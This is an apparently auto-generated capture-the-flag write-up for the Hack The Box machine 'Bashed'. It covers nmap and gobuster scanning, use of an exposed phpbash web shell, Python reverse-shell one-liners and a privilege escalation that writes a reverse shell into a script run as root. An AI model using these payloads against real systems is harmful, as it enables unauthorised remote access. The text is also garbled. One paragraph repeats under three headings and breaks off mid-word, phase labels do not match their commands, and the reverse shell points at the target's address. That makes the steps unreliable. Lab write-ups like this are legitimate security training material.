# Bashed - Linux (Easy)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C81B1C631E253538`
> Repository: darth-web/HackTheBox
> Original path: Bashed/Readme.md
> Source: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Bashed/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This box is inspired by Phpbash by Arrexel, a standalone, semi-interactive web shell. This is a fairly quick and straightforward box and as a result, this will be a relatively short writeup.

## Concept

This box is inspired by Phpbash by Arrexel, a standalone, semi-interactive web shell. This is a fairly quick and straightforward box and as a result, this will be a relatively short writeup.

## Objective

Reproduce the documented solution for Bashed - Linux (Easy) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Gobuster Recon
- Gobuster Recon (command 2)
- Gobuster Recon (command 3)

## Tools

nmap, gobuster, netcat, python

## Phases

### enumeration: Enumeration

I began Enumeration by running a Nmap script on the target which only indicated that HTTP (Port 80) was worth checking out.

```bash
sudo nmap -sV -sC -A -T4 $machine_IP -vv

-sV Version Scan
-sC - Script Scan
-A - Aggresive Scan
-T4 - Aggresive Timing Template
-vv - very verbose
```

### recon: Gobuster Recon

Enumerating Port 80, I ran Gobuster on the target, specifying certain extensions - .php, .js, .html, .txt This provided a variety of directories mapped to the target. Meanwhile, I manually crawled the target and making the connection between the GitHub Repo and the target set me up well for what was to come. Traversing through the results of the Gobuster scan led me to /dev which contained phpbash.php. Executing Phpbash gave me a web based shell providing me with a www-data user foothold with th

```bash
sudo gobuster dir -u "$machine_IP" -w "wordlist" -t50 -x php,js,html,txt

"-w" - specify wordlist
"-t 50" - 50 Threads
"-x" - flag to specify directory extensions
```

### recon: Gobuster Recon (command 2)

Enumerating Port 80, I ran Gobuster on the target, specifying certain extensions - .php, .js, .html, .txt This provided a variety of directories mapped to the target. Meanwhile, I manually crawled the target and making the connection between the GitHub Repo and the target set me up well for what was to come. Traversing through the results of the Gobuster scan led me to /dev which contained phpbash.php. Executing Phpbash gave me a web based shell providing me with a www-data user foothold with th

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("$machine_IP","LPORT"));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

### recon: Gobuster Recon (command 3)

Enumerating Port 80, I ran Gobuster on the target, specifying certain extensions - .php, .js, .html, .txt This provided a variety of directories mapped to the target. Meanwhile, I manually crawled the target and making the connection between the GitHub Repo and the target set me up well for what was to come. Traversing through the results of the Gobuster scan led me to /dev which contained phpbash.php. Executing Phpbash gave me a web based shell providing me with a www-data user foothold with th

```bash
python -c 'import pty; pty.spawn("/bin/sh")'
```

### privilege_escalation: Privilege Escalation

After getting the user flag, I ran sudo -l on the target to identify what can be run as the root user, which shows that the user can run the scriptmanager scripts without requiring root access. I was able to move to the scriptmanager directory with the following command to get a bash shell After getting access to the scripts in the directory, I recycled the reverse shell payload by changing the LPORT number from the initial reverse shell to get user foothold and appending it to the end of cool.p

```bash
echo "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$machine_IP\","LPORT"));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);" > cool.py
```

**Expected:** sudo -u scriptmanager /bin/bash

## Source

- Repository: `darth-web/HackTheBox`
- Path: `Bashed/Readme.md`
- Commit: `6b3727180d967815cad4c88509526ae037cb87e2`
- URL: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Bashed/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
